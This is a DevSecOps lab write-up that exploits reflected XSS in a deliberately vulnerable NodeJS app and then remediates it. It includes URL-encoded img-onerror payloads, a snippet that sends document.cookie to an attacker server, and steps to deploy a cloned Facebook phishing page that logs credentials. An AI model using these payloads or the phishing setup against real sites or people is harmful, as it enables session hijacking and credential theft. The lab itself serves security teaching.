## Problem Statement

- Deploy a NodeJS based application on the provided server.

https://github.com/Opstree-Learning/xss
- Remediate the application for the XSS prevention.
- Deploy to the phishing page for Facebook and try to capture some usernames and passwords.

https://github.com/SheehabMuhammad/fb-phishing

## Solution XSS

**Step1: Deploy the NodeJS based application**

Clone the repository first

```shell
git clone https://github.com/Opstree-Learning/xss.git
```

Install NPM on the system

```shell
sudo apt install nodejs npm
```

Install NodeJS based dependencies

```shell
cd xss
npm install
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/2.png)

Start the Nodejs application

```shell
node server.js 0.0.0.0
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/3.png)

Open the webpage on http://<public_ip>:3000

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/4.png)

**Step2: Injecting XSS vulnerability

Cross-Site Scripting (XSS) attacks are a type of injection, in which malicious scripts are injected into otherwise benign and trusted websites. XSS attacks occur when an attacker uses a web application to send malicious code, generally in the form of a browser side script, to a different end-user.

Now first open developer options in chrome

Press F12 and select console

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/5.png)

Now we will try to run javascript on the following web page

This will pop up an alert with hi

copy it and paste it to the chrome console and get the encodeduri.

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/6.png)

Now add this to the search query. It will look like this.

```
http://<public_ip>:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(%27hi%27)%22%3E
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/7.png)

Now go on Application in Developer Mode and Under storage select cookies.

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/8.png)

There you can see the current cookie. Let's see if we can get this.

```
<img src="does-not-exist" onerror="alert(document.cookie)">
```

Add this to the chrome console and get the encoded URI which we can add in URL.

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/9.png)

Encode the above and use it as the search query

```
http://<public_ip>:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(document.cookie)%22%3E
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/10.png)

If successful, you should see the contents of the session cookie printed in an alert pop-up.

**Step3: Start a hacker server of NodeJS**

```shell
node evil-server.js 0.0.0.0
```

We will run this javascript, Add this javascript to the console.

```shell
var img = document.createElement('img');
img.src = 'http://<public_ip>:3001/cookie?data=' + document.cookie;
document.querySelector('body').appendChild(img);
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/15.png)

and copy the HTML link in chrome

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/12.png)

Check the terminal window of the evil server. Can you see the contents of the session cookie?

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/16.png)

## Solution Phishing Page

Deploy to the phishing page for Facebook and try to capture some usernames and passwords. Clone the code which will be used.

```shell
git clone https://github.com/SheehabMuhammad/fb-phishing.git
```

Now we need to install apache2 and PHP. To install execute the following commands

```shell
sudo apt-get install apache2
sudo apt-get install php
```

Now copy the content of the file.

```shell
cd fb-phishing/
sudo cp -r * /var/www/html/
```

In browser open, http://<public_ip>/index.php

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/22.png)

Add your username and password or any dummy value.

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/24.png)

Now all your added data is stored in access logs.

```shell
cd /var/log/apache2
cat access.log
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/23.png)

## Good to Do (Remediate the NodeJS app)

Open file from XSS directory public/index.html. At line 46 you can see a function showQueryAndResults.

```js
function showQueryAndResults(q, results) {

	var resultsEl = document.querySelector('#results');
	var html = '';

	html += '<p>Your search query:</p>';
	html += '<pre>' + q + '</pre>';
	html += '<ul>';

	for (var index = 0; index < results.length; index++) {
		html += '<li>' + results[index] + '</li>';
	}

	html += '</ul>';

	resultsEl.innerHTML = html;
}
```

This function is taking the search query (q) and inserts it as HTML into the

element. And since HTML allows JavaScript to be run inline via a number of different attributes, this provides a nice opportunity for XSS.
There are a number of techniques we can use to prevent this particular XSS vulnerability.

We can change our application/website code to treat user input (the q parameter) strictly as text content

So let's replace the function with a new function that takes user input strictly as text content.

```js
function showQueryAndResults(q, results) {

	var resultsEl = document.querySelector('#results');
	var html = '';

	html += '<p>Your search query:</p>';
	html += '<pre></pre>';
	html += '<ul>';

	for (var index = 0; index < results.length; index++) {
		html += '<li>' + results[index] + '</li>';
	}

	html += '</ul>';

	resultsEl.innerHTML = html;

	var queryTextEl = document.querySelector('#results pre');
	queryTextEl.textContent = q;
}
```

Run NodeJS application again.

```shell
node server.js 0.0.0.0
```

Now iterate the steps again. Let's check if we can get the alert pop up.

```
http://<public_ip>:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(%27hi%27)%22%3E
```

Paste this in the browser and you can see. It is taking onerror(alert) as text and won't show you an alert box.

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/20.png)

Let's see if we can get the cookie id

```
http://<public_ip>:3000/?q=%3Cimg%20src%3D%22does-not-exist%22%20onerror%3D%22alert(document.cookie)%22%3E
```

![](https://github.com/PrashantKumar1291998/DevSecOps/wiki/images/lab2/21.png)
